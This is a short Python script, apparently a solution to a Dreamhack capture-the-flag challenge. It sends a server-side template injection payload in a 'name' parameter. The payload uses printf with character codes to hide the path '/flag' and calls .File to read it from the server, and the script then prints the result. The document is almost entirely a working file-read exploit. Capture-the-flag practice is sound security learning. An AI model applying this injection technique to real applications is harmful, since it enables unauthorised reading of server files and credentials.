import requests

url = 'http://host3.dreamhack.games:8449/'
s = requests.Session()

payload = '{{ .File (printf "%c%c%c%c%c" 47 102 108 97 103) }}'

res = s.get(url, params={
    'name': payload  
})

print("Flag:", res.text)